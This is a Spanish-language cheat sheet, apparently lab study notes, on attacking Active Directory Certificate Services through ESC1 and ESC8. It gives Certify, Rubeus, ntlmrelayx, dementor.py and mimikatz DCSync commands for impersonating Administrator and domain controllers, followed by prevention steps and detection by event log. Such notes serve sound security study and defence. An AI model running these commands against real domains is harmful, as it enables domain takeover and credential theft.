---
tags:
  - activedirectory
  - adcs
  - esc1
  - esc8
  - certificates
---
## Conceptos Clave (TL;DR)

- **AD CS** (Certificate Services) es un vector top desde el paper "Certified Pre-Owned" (SpectreOps). Ventajas para el atacante: certificados válidos 1+ año, el reset de password **no** los invalida, y comprometer la CA permite forjar "Golden Certificates".
- **ESC1**: template donde cualquiera puede enrolar + **CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT** (el solicitante pone el SAN) + sin aprobación del manager + uso de Client Authentication -> pedir un cert como cualquier usuario (ej. Administrator).
- **ESC8**: coerción (PrinterBug) + relay a la web enrollment de ADCS (si no fuerza HTTPS) para obtener un cert del DC coercionado.

## Herramientas Clave

| Herramienta | Uso |
|---|---|
| Certify | `find /vulnerable`, `request` |
| Rubeus | `asktgt` con el certificado |
| openssl | Convertir PEM a PFX |
| impacket-ntlmrelayx | Relay a ADCS (ESC8) |

## Cheat Sheet de Comandos

### ESC1
```powershell
# 1. Buscar templates vulnerables
.\Certify.exe find /vulnerable

# 2. Pedir un cert como Administrator (altname = SAN)
.\Certify.exe request /ca:PKI.eagle.local\eagle-PKI-CA /template:UserCert /altname:Administrator
```
```bash
# 3. PEM -> PFX (Enter sin password)
sed -i 's/\s\s\+/\n/g' cert.pem
openssl pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out cert.pfx
```
```powershell
# 4. TGT con el certificado (PKINIT)
.\Rubeus.exe asktgt /domain:eagle.local /user:Administrator /certificate:cert.pfx /dc:dc1.eagle.local /ptt
dir \\dc1\c$
```

### ESC8 (relay a ADCS)
```bash
# 1. Relay a la web enrollment pidiendo el template DomainController
impacket-ntlmrelayx -t http://172.16.18.15/certsrv/default.asp --template DomainController -smb2support --adcs

# 2. Coercionar a DC2 para que conecte a Kali
python3 ./dementor.py 172.16.18.20 172.16.18.4 -u bob -d eagle.local -p Slavi123
```
```powershell
# 3. Usar el cert base64 obtenido para pedir el TGT del DC
.\Rubeus.exe asktgt /user:DC2$ /ptt /certificate:MIIRbQIBAz...
# 4. DCSync como el DC
.\mimikatz.exe "lsadump::dcsync /user:Administrator" exit
```

## Prevención

- ESC1: quitar el flag `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` o exigir **CA certificate manager approval**.
- ESC8: forzar **HTTPS** en la web enrollment (el relay falla).
- Escanear regularmente con Certify.

## Detección (logs)

- La CA genera **4886** (petición recibida) y **4887** (certificado emitido). No muestran el SAN; hay que abrir el certificado o usar `certutil -view`.
- El uso del cert para autenticarse genera **4768** (con info de logon por certificado) desde una IP que no es la del DC.
- En ESC8, en el 4886/4887 aparece el **template name** si viene de un relay, cosa que no ocurre si el DC lo pide por sí mismo (posible indicador).
- Los 4886/4887 se generan en la máquina de la CA (PKI), no en el DC. Consultarlos remotamente:

```powershell
Enter-PSSession PKI
Get-WinEvent -FilterHashtable @{Logname='Security'; ID='4886'}
$events = Get-WinEvent -FilterHashtable @{Logname='Security'; ID='4886'}
$events[0] | Format-List -Property *   # Requester, Request ID, CertificateTemplate
```
